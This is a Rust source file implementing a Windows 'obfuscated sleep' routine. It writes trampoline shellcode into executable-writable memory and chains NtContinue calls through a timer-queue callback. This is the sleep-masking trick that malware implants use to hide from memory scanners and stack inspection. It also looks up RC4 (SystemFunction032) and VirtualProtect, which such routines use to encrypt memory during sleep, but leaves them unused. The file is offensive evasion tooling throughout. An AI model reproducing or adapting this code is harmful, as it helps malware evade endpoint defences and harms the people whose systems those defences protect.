#![allow(unsafe_code)]

use std::ffi::c_void;
use std::time::Duration;

#[cfg(windows)]
use windows::Win32::{
    Foundation::{CloseHandle, HANDLE, BOOLEAN, INVALID_HANDLE_VALUE},
    System::{
        Diagnostics::Debug::CONTEXT,
        Diagnostics::ToolHelp::{
            CreateToolhelp32Snapshot, Thread32First, Thread32Next, TH32CS_SNAPTHREAD, THREADENTRY32,
        },
        LibraryLoader::{GetModuleHandleA, GetProcAddress, LoadLibraryA},
        Threading::{
            CreateEventW, CreateTimerQueue, WaitForSingleObject,
            OpenThread, SuspendThread, ResumeThread, THREAD_SUSPEND_RESUME, 
            GetCurrentProcessId, GetCurrentThreadId,
        },
    },
};



#[cfg(windows)]
pub fn obfuscated_sleep(duration: Duration) {
    let sleep_time_ms = duration.as_millis() as u32;

    unsafe {
        let ntdll = LoadLibraryA(windows::core::s!("ntdll.dll")).unwrap();
        let advapi32 = LoadLibraryA(windows::core::s!("advapi32.dll")).unwrap();
        let kernel32 = GetModuleHandleA(windows::core::s!("kernel32.dll")).unwrap();
        
        let _rtl_capture_context_addr = GetProcAddress(kernel32, windows::core::s!("RtlCaptureContext")).unwrap();
        let _virtual_protect_addr = GetProcAddress(kernel32, windows::core::s!("VirtualProtect")).unwrap();
        let set_event_addr = GetProcAddress(kernel32, windows::core::s!("SetEvent")).unwrap();
        let wait_for_single_object_addr = GetProcAddress(kernel32, windows::core::s!("WaitForSingleObject")).unwrap();
        
        let _system_function_032_addr = GetProcAddress(advapi32, windows::core::s!("SystemFunction032")).unwrap();
        let nt_continue_addr = GetProcAddress(ntdll, windows::core::s!("NtContinue")).unwrap();
        let rtl_exit_user_thread_addr = GetProcAddress(ntdll, windows::core::s!("RtlExitUserThread")).unwrap();

        // Use MANUAL RESET event (true) so ALL threads wake up when signaled
        let h_event = CreateEventW(None, true, false, None).unwrap();
        let h_timer_queue = CreateTimerQueue().unwrap();

        // We need an event to wait on
        // ---------------------------------------------------------
        // Build the ROP Chains in the Context Structures
        struct ObfVars {
            contexts: [CONTEXT; 3],
            sleep_time_ms: u32,
            h_event: HANDLE,
            wait_for_single_object_addr: u64,
            set_event_addr: u64,
            rtl_exit_user_thread_addr: u64,
            nt_continue_addr: u64,
            trampoline_base: u64,
            restored: bool,
        }
        
        let layout = std::alloc::Layout::new::<ObfVars>();
        let obf_vars_ptr = std::alloc::alloc_zeroed(layout) as *mut ObfVars;
        let obf_vars = &mut *obf_vars_ptr;
        
        obf_vars.sleep_time_ms = sleep_time_ms;
        obf_vars.h_event = h_event;
        obf_vars.wait_for_single_object_addr = wait_for_single_object_addr as u64;
        obf_vars.set_event_addr = set_event_addr as u64;
        obf_vars.rtl_exit_user_thread_addr = rtl_exit_user_thread_addr as u64;
        obf_vars.nt_continue_addr = nt_continue_addr as u64;

        let shellcode_addr = windows::Win32::System::Memory::VirtualAlloc(
            None,
            0x1000,
            windows::Win32::System::Memory::MEM_COMMIT | windows::Win32::System::Memory::MEM_RESERVE,
            windows::Win32::System::Memory::PAGE_EXECUTE_READWRITE,
        );

        obf_vars.trampoline_base = shellcode_addr as u64;

        // Build 2 trampolines to perfectly sequence the ROP chain
        let mut shellcode: Vec<u8> = vec![];
        for i in 1..=2 {
            // mov rcx, &contexts[i]
            shellcode.extend_from_slice(&[0x48, 0xB9]);
            let context_ptr = &mut obf_vars.contexts[i] as *mut _ as u64;
            shellcode.extend_from_slice(&context_ptr.to_le_bytes());

            // mov rdx, 0 (TestAlert = FALSE)
            shellcode.extend_from_slice(&[0x48, 0x31, 0xD2, 0x90, 0x90, 0x90, 0x90]); // 7 bytes to match previous length

            // mov rax, nt_continue_addr
            shellcode.extend_from_slice(&[0x48, 0xB8]);
            shellcode.extend_from_slice(&(nt_continue_addr as u64).to_le_bytes());

            // jmp rax
            shellcode.extend_from_slice(&[0xFF, 0xE0]);
        }

        std::ptr::copy_nonoverlapping(shellcode.as_ptr(), shellcode_addr as *mut u8, shellcode.len());

        unsafe extern "system" fn timer_callback(param: *mut c_void, _timer_or_wait_fired: BOOLEAN) {
            unsafe {
            let obf_vars = &mut *(param as *mut ObfVars);

            // Capture the context of the current thread
            let rtl_capture_context: unsafe extern "system" fn(*mut CONTEXT) = std::mem::transmute(
                windows::Win32::System::LibraryLoader::GetProcAddress(
                    windows::Win32::System::LibraryLoader::GetModuleHandleA(windows::core::s!("ntdll.dll")).unwrap(),
                    windows::core::s!("RtlCaptureContext")
                ).unwrap()
            );
            
            let mut original_context = std::mem::zeroed::<CONTEXT>();
            rtl_capture_context(&mut original_context);
            
            if obf_vars.restored {
                obf_vars.restored = false;
                return;
            }
            obf_vars.restored = true;
            
            obf_vars.contexts[0] = original_context;
            obf_vars.contexts[0].ContextFlags = windows::Win32::System::Diagnostics::Debug::CONTEXT_FLAGS(0x10000b);

            let base_rsp = obf_vars.contexts[0].Rsp;
            let trampoline_base = obf_vars.trampoline_base;

            // Context 0: WaitForSingleObject (Sleep)
            let mut safe_rsp = base_rsp - 0x1000; // Increase stack gap to prevent overlapping with timer thread
            safe_rsp &= !0xF; // 16-byte align
            let caller_rsp = safe_rsp - 0x20; // 32 bytes shadow space
            let final_rsp = caller_rsp - 0x8; // Simulate CALL pushing return address
            
            obf_vars.contexts[0].Rsp = final_rsp;
            *(obf_vars.contexts[0].Rsp as *mut u64) = trampoline_base; // Returns to Trampoline 1
            
            obf_vars.contexts[0].Rip = obf_vars.wait_for_single_object_addr;
            obf_vars.contexts[0].Rcx = 0xFFFFFFFFFFFFFFFF; // GetCurrentProcess()
            obf_vars.contexts[0].Rdx = obf_vars.sleep_time_ms as u64;

            // Context 1: SetEvent
            obf_vars.contexts[1] = obf_vars.contexts[0];
            let mut safe_rsp = base_rsp - 0x1200;
            safe_rsp &= !0xF;
            let caller_rsp = safe_rsp - 0x20;
            let final_rsp = caller_rsp - 0x8;
            obf_vars.contexts[1].Rsp = final_rsp;
            *(obf_vars.contexts[1].Rsp as *mut u64) = trampoline_base + 29; // Returns to Trampoline 2
            
            obf_vars.contexts[1].Rip = obf_vars.set_event_addr;
            obf_vars.contexts[1].Rcx = obf_vars.h_event.0 as u64;

            // Context 2: Cleanly restore original thread pool worker context
            obf_vars.contexts[2] = original_context;
            
            // Kick off the ROP chain!
            let nt_continue: unsafe extern "system" fn(*mut CONTEXT, BOOLEAN) = std::mem::transmute(obf_vars.nt_continue_addr);
            nt_continue(&mut obf_vars.contexts[0], BOOLEAN(0));
            }
        }
        
        let flags = windows::Win32::System::Threading::WORKER_THREAD_FLAGS(0); // Standard worker thread
        
        let mut timer_handle = HANDLE(0);
        windows::Win32::System::Threading::CreateTimerQueueTimer(
            &mut timer_handle, 
            h_timer_queue, 
            Some(timer_callback), 
            Some(obf_vars_ptr as *const c_void), 
            100, 
            0, 
            flags
        ).unwrap();
        
        WaitForSingleObject(h_event, windows::Win32::System::Threading::INFINITE);
        
        // Use INVALID_HANDLE_VALUE (-1) to WAIT for the worker thread to finish completely!
        // This eliminates the race condition where DeleteTimerQueueEx was returning immediately
        // while the worker thread was still restoring its context.
        let _ = windows::Win32::System::Threading::DeleteTimerQueueEx(h_timer_queue, INVALID_HANDLE_VALUE);
        let _ = CloseHandle(h_event);
        
        windows::Win32::System::Memory::VirtualFree(shellcode_addr, 0, windows::Win32::System::Memory::MEM_RELEASE).unwrap();
        std::alloc::dealloc(obf_vars_ptr as *mut u8, layout);
    }
}

#[cfg(not(windows))]
pub fn obfuscated_sleep(duration: Duration) {
    std::thread::sleep(duration);
}
